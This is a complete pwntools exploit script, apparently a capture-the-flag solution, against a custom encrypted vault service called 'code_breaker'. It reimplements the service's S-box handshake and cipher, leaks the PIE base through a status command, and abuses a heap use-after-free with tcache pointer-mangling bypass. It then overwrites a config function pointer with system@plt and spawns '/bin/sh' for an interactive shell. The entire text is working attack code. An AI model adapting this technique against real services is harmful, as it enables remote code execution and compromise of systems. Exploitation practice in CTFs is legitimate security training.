#!/usr/bin/env python3
from pwn import *

context.binary = ELF('./code_breaker')
context.log_level = 'info'

DEFAULT_AUDIT_OFF = 0x1390
CONFIG_FN_OFF     = 0x40c0
SYSTEM_PLT_OFF    = 0x1150

SBOX = [
    0xb7, 0x82, 0xbf, 0xe0, 0x03, 0xb6, 0xe9, 0x93, 0x10, 0x61, 0x25, 0xdc, 0xea, 0xa4, 0x34, 0xd2,
    0x1c, 0x7a, 0xe5, 0x22, 0xcb, 0x68, 0x91, 0xda, 0xee, 0x97, 0xd8, 0x6a, 0xeb, 0x1d, 0x70, 0xf9,
    0x18, 0xaa, 0xf6, 0xb1, 0xb2, 0x71, 0xbb, 0xa6, 0xc8, 0x4b, 0x99, 0x28, 0xd4, 0xf1, 0x42, 0xa9,
    0xb9, 0xe1, 0x05, 0x63, 0x48, 0xa5, 0x72, 0xae, 0xef, 0x8b, 0xaf, 0x04, 0x81, 0x60, 0x12, 0xd7,
    0x6d, 0x07, 0x0a, 0x17, 0x5d, 0xf8, 0x47, 0xb5, 0xe4, 0x3f, 0x86, 0xf3, 0xca, 0x6c, 0x2f, 0x45,
    0xb3, 0x6f, 0x8e, 0x94, 0x9a, 0xb0, 0xec, 0x08, 0xd1, 0xac, 0x66, 0x37, 0xa2, 0x50, 0x38, 0x4c,
    0x6b, 0x74, 0x29, 0x78, 0x5c, 0x4d, 0xbc, 0xa3, 0xff, 0x77, 0xe7, 0x39, 0x85, 0x67, 0xf2, 0x89,
    0x1f, 0x96, 0xab, 0xa1, 0x26, 0x3b, 0x46, 0xe8, 0x0f, 0xd6, 0x15, 0x23, 0x9d, 0x3d, 0xe6, 0x21,
    0x06, 0x1a, 0xcd, 0x7d, 0xc1, 0x98, 0x7b, 0x1b, 0xc0, 0xa8, 0x59, 0x2e, 0xa7, 0x54, 0x7e, 0x2a,
    0xdf, 0xc4, 0x19, 0x30, 0x69, 0x87, 0x2b, 0xed, 0xf4, 0xf0, 0x24, 0xfb, 0x4e, 0xd5, 0x0b, 0x55,
    0xe3, 0x27, 0x11, 0xbd, 0x0d, 0x4f, 0x56, 0xba, 0x62, 0x01, 0xfc, 0x64, 0x9e, 0x31, 0x33, 0xad,
    0x20, 0x7f, 0xcf, 0x9f, 0x02, 0x41, 0x9b, 0x36, 0xbe, 0x8c, 0x80, 0x35, 0xd0, 0x13, 0xfa, 0x09,
    0x7c, 0x52, 0xd3, 0x5a, 0x92, 0x00, 0x75, 0xc9, 0x58, 0x40, 0xf7, 0x44, 0x8f, 0xe2, 0x3e, 0xfd,
    0xa0, 0xc5, 0x57, 0x95, 0x14, 0x8d, 0x65, 0x73, 0x79, 0x9c, 0xdb, 0xd9, 0xce, 0x5e, 0x51, 0xb4,
    0xcc, 0xde, 0x8a, 0xf5, 0x32, 0x3a, 0x1e, 0x0c, 0x5f, 0xfe, 0xc7, 0x4a, 0xdd, 0x2c, 0x0e, 0x2d,
    0x83, 0x49, 0x53, 0xc6, 0x84, 0x6e, 0x88, 0x3c, 0x5b, 0x16, 0xb8, 0x76, 0xc3, 0x43, 0x90, 0xc2,
]

KEY_LEN = 16
SLOT_SZ = 0x80

def derive_key(s_nonce, c_nonce):
    combined = list(s_nonce) + list(c_nonce)
    key = [0] * KEY_LEN
    for rnd in range(4):
        for i in range(KEY_LEN):
            idx = (combined[(rnd * 8 + i) % 32] ^ key[i]) & 0xFF
            key[i] = (SBOX[idx] ^ combined[(i + rnd * 3) % 32]) & 0xFF
            key[i] = ((key[i] << 3) | (key[i] >> 5)) & 0xFF
    return bytes(key)

def compute_auth(key):
    token = bytearray(KEY_LEN)
    for i in range(KEY_LEN):
        token[i] = SBOX[key[i]] ^ key[(i + 5) % KEY_LEN]
    return bytes(token)

class CodeBreaker:
    def __init__(self, p):
        self.p = p
        self.key = None
        self.tx_ctr = 0
        self.rx_ctr = 0

    def _crypt(self, data, ctr_attr):
        ctr = getattr(self, ctr_attr)
        out = bytearray(len(data))
        for i in range(len(data)):
            ks = SBOX[(self.key[i % KEY_LEN] + ctr) & 0xFF]
            out[i] = data[i] ^ ks
            ctr += 1
        setattr(self, ctr_attr, ctr)
        return bytes(out)

    def send_raw(self, data):
        self.p.send(struct.pack('>H', len(data)) + data)

    def recv_raw(self):
        hdr = self.p.recvn(2)
        length = struct.unpack('>H', hdr)[0]
        return self.p.recvn(length) if length else b''

    def send_enc(self, data):
        self.send_raw(self._crypt(data, 'tx_ctr'))

    def recv_enc(self):
        return self._crypt(self.recv_raw(), 'rx_ctr')

    def handshake(self):
        hello = self.recv_raw()
        assert hello[0] == 0x01
        s_nonce = hello[1:17]

        c_nonce = os.urandom(16)
        self.send_raw(bytes([0x02]) + c_nonce)

        self.key = derive_key(s_nonce, c_nonce)
        self.tx_ctr = 0
        self.rx_ctr = 0

        token = compute_auth(self.key)
        self.send_enc(bytes([0x03]) + token)

        reply = self.recv_enc()
        assert reply[0] == 0x04 and reply[1] == 0x00
        log.info('authenticated')

    def store(self, idx, data):
        sz = len(data)
        self.send_enc(bytes([0x10, idx, (sz >> 8) & 0xFF, sz & 0xFF]) + data)
        r = self.recv_enc()
        assert r[1] == 0x00, f'STORE failed: {r.hex()}'

    def load(self, idx):
        self.send_enc(bytes([0x11, idx]))
        r = self.recv_enc()
        assert r[1] == 0x00, f'LOAD failed: {r.hex()}'
        sz = (r[2] << 8) | r[3]
        return r[4:4 + sz]

    def update(self, idx, data):
        sz = len(data)
        self.send_enc(bytes([0x12, idx, (sz >> 8) & 0xFF, sz & 0xFF]) + data)
        r = self.recv_enc()
        assert r[1] == 0x00, f'UPDATE failed: {r.hex()}'

    def delete(self, idx):
        self.send_enc(bytes([0x13, idx]))
        r = self.recv_enc()
        assert r[1] == 0x00, f'DELETE failed: {r.hex()}'

    def copy(self, dst, src):
        self.send_enc(bytes([0x14, dst, src]))
        r = self.recv_enc()
        assert r[1] == 0x00, f'COPY failed: {r.hex()}'

    def status(self):
        self.send_enc(bytes([0x16]))
        r = self.recv_enc()
        assert r[0] == 0x16 and r[1] == 0x00, f'STATUS failed: {r.hex()}'
        return r[2:]

    def echo_trigger(self, data):
        self.send_enc(bytes([0x15]) + data)

def conn():
    if args.REMOTE:
        return remote(args.HOST or 'localhost', int(args.PORT or 26002))
    return process('./code_breaker')

def solve():
    p = conn()
    e = context.binary
    c = CodeBreaker(p)

    c.handshake()

    cfg_data = c.status()
    cfg_fn_leak = u64(cfg_data[:8])
    pie_base = cfg_fn_leak - DEFAULT_AUDIT_OFF
    log.info(f'PIE base:    {pie_base:#x}')

    CONFIG_FN = pie_base + CONFIG_FN_OFF
    SYSTEM_PLT = pie_base + SYSTEM_PLT_OFF
    log.info(f'vault_cfg.fn @ {CONFIG_FN:#x}')
    log.info(f'system@plt   @ {SYSTEM_PLT:#x}')

    c.store(0, b'A' * SLOT_SZ)
    c.copy(2, 0)
    c.delete(0)

    leaked = c.load(0)
    heap_key = u64(leaked[:8])
    log.info(f'heap key: {heap_key:#x}')

    c.store(3, b'B' * SLOT_SZ)
    c.store(4, b'C' * SLOT_SZ)
    c.delete(4)
    c.delete(3)

    mangled = heap_key ^ CONFIG_FN
    log.info(f'mangled target: {mangled:#x}')
    c.update(0, p64(mangled))

    c.store(5, b'D' * SLOT_SZ)
    c.store(6, p64(SYSTEM_PLT).ljust(SLOT_SZ, b'\x00'))

    log.info('triggering system("/bin/sh") via ECHO...')
    c.echo_trigger(b'/bin/sh\x00')

    log.success('shell!')
    p.interactive()

if __name__ == '__main__':
    solve()
